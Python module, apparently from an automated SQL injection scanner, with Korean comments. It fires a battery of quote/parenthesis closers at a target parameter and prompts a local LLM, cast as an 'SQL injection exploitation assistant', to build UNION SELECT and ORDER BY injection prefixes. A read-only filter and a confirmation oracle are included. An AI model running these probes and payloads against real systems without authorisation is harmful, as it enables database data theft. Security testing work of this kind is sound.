"""LLMPoCAdvisor — 결정론 UNION 빌더가 '컨텍스트 발견 실패'일 때 비표준 주입 컨텍스트를 제안.

증거 기반(핵심): 한 방 추측이 아니라, 먼저 **결정론 차등 프로브 배터리**(여러 닫기 후보를
실제 주입)로 각 응답(에러 제목/성공/길이)을 모아 LLM 에게 '눈'을 준다. 에러가 사라지는(OK)
닫기가 올바른 컨텍스트 탈출이다. LLM 은 그 증거로 탈출 스타일을 제안만 하고, 확정은 그대로
센티넬 오라클(a*b 곱)이 한다(0 FP). 제안 payload 는 실행 전 read-only 필터 통과 필수.

불변식: LLM 은 '스타일 제안'만. 틀린/가짜 스타일은 오라클이 기각 → 복구 실패일 뿐 FP 아님.
"""

from __future__ import annotations

import html
import json
import re
from typing import Any

import requests

from ..core.urls import set_query_param
from ..verify.poc_safety import is_read_only

# 닫기 후보(따옴표×괄호 깊이×주석). base_val 앞에 붙여 차등 프로브로 '어느 닫기가 에러를 없애나'.
_CLOSERS = ["", "'", "')", "'))", "'-- ", "')-- ", "'))-- ", '"', '")', ")", ")-- "]

_SYSTEM = (
    "너는 SQL Injection 익스플로잇 보조자다. 입력이 SQL 에 결합돼 SQLi 가 **이미 확정**됐으나,"
    " 표준 UNION 컨텍스트로는 재구성에 실패했다. 아래 '차등 프로브 응답'은 여러 '닫기 후보'를"
    " 주입한 결과다. **구문 에러가 사라져 OK 가 된 닫기가 올바른 컨텍스트 탈출**이다"
    " (예: q=\"1'))-- \" 가 OK 면 `'))`+주석이 정답). 그 닫기로 UNION 스타일을 구성하라.\n"
    "각 스타일은 3개 문자열: union_pre(‘UNION SELECT ’ 앞 접두), order_pre(‘정수’ 앞 접두로"
    " ORDER BY 탐침용), suf(끝 주석). 예: 닫기가 `'))` 면 →"
    " union_pre=\"x')) UNION SELECT \", order_pre=\"1')) ORDER BY \", suf=\"-- \".\n"
    "에러를 없앤 닫기를 1순위로, 인접 변형(괄호 수±1)을 1~2개 더. 최대 4개.\n"
    "반드시 JSON 하나만:\n"
    '{"styles":[{"ctx":"string-paren2","union_pre":"x\')) UNION SELECT ",'
    '"order_pre":"1\')) ORDER BY ","suf":"-- "}]}\n'
    "- **읽기전용 SELECT/UNION 만.** INSERT/UPDATE/DELETE/DROP/; 등 쓰기·스택쿼리 금지.\n"
    "- JSON 객체 하나만, 그 외 텍스트 금지. 설명 금지."
)


class LLMPoCAdvisor:
    def __init__(self, client: Any = None, model: str = "qwen2.5:7b",
                 verbose: bool = False, timeout: float = 8.0) -> None:
        if client is None:
            from ..llm.client import OllamaClient
            client = OllamaClient(model=model)
        self.client = client
        self.verbose = verbose
        self.timeout = timeout

    def available(self) -> bool:
        try:
            return self.client.is_available()
        except Exception:  # noqa: BLE001
            return False

    # --- 결정론 차등 프로브(LLM 의 '눈') ------------------------------------
    def _probe_battery(self, target: Any, base_val: str, cookies: dict) -> str:
        rows: list[str] = []
        for c in _CLOSERS:
            probe = f"{base_val}{c}"
            ok, _why = is_read_only(probe)
            if not ok:                     # 안전필터(방어적) — 닫기 후보는 보통 읽기전용
                continue
            try:
                if target.kind == "json_body":
                    body = dict(target.body_template or {})
                    body[target.param] = probe
                    r = requests.request((target.method or "POST").upper(), target.url,
                                         json=body, cookies=cookies, timeout=self.timeout)
                else:
                    r = requests.get(set_query_param(target.url, target.param, probe),
                                     cookies=cookies, timeout=self.timeout)
                text = r.text or ""
            except Exception:  # noqa: BLE001
                rows.append(f"  q={probe!r} -> (요청 실패)")
                continue
            m = (re.search(r"Error:\s*([^<\n]+)", text)
                 or re.search(r"(SQLITE_ERROR|SQL error|syntax error|ORA-\d+|"
                              r"you have an error in your sql)[^<\n]*", text, re.I))
            if m:
                rows.append(f"  q={probe!r} -> ERROR: {html.unescape(m.group(0)).strip()[:100]}")
            else:
                rows.append(f"  q={probe!r} -> OK(에러없음), len={len(text)}")
        return "차등 프로브 응답(닫기 후보별):\n" + "\n".join(rows)

    def propose_styles(self, target: Any, cookies: dict | None = None,
                       base_val: str = "1", max_styles: int = 4, retries: int = 2) -> list:
        """차등 프로브로 증거를 모아 LLM 에게 탈출 스타일을 제안받는다(flaky 흡수 위해 재시도).

        반환: (ctx, union_pre, order_pre, suf) 튜플 목록. 확정은 호출측 오라클이 한다.
        """
        if not self.available():
            return []
        cookies = cookies or {}
        evidence = self._probe_battery(target, base_val, cookies)
        if self.verbose:
            print("[PoC자문] " + evidence)
        for _ in range(max(1, retries + 1)):
            styles = self._ask(base_val, evidence, max_styles)
            if styles:
                if self.verbose:
                    print(f"[PoC자문] 스타일 후보 {len(styles)}개: {[s[0] for s in styles]}")
                return styles
        if self.verbose:
            print("[PoC자문] 스타일 제안 실패(재시도 소진)")
        return []

    def _ask(self, base_val: str, evidence: str, max_styles: int) -> list:
        user = (f"원래 입력값: {base_val!r}\n{evidence}\n"
                "이 컨텍스트를 탈출하는 UNION 스타일을 JSON 으로 제안하라.")
        try:
            result = self.client.chat(
                [{"role": "system", "content": _SYSTEM},
                 {"role": "user", "content": user}])
        except Exception:  # noqa: BLE001
            return []
        data = _parse_json(getattr(result, "content", "") or "")
        if not isinstance(data, dict):
            return []
        out: list = []
        for s in (data.get("styles") or [])[:max_styles]:
            if not isinstance(s, dict):
                continue
            up, op, sf = s.get("union_pre"), s.get("order_pre"), s.get("suf")
            if not (isinstance(up, str) and isinstance(op, str) and isinstance(sf, str)):
                continue
            if "union select" not in up.lower():   # UNION 접두 형식 방어
                continue
            out.append((str(s.get("ctx") or "llm")[:40], up, op, sf))
        return out


def _parse_json(text: str) -> dict | None:
    if not text:
        return None
    m = re.search(r"\{.*\}", text, re.DOTALL)   # greedy: 첫 { ~ 마지막 } (끝 잡음 무시)
    if not m:
        return None
    try:
        obj = json.loads(m.group(0))
        return obj if isinstance(obj, dict) else None
    except json.JSONDecodeError:
        return None
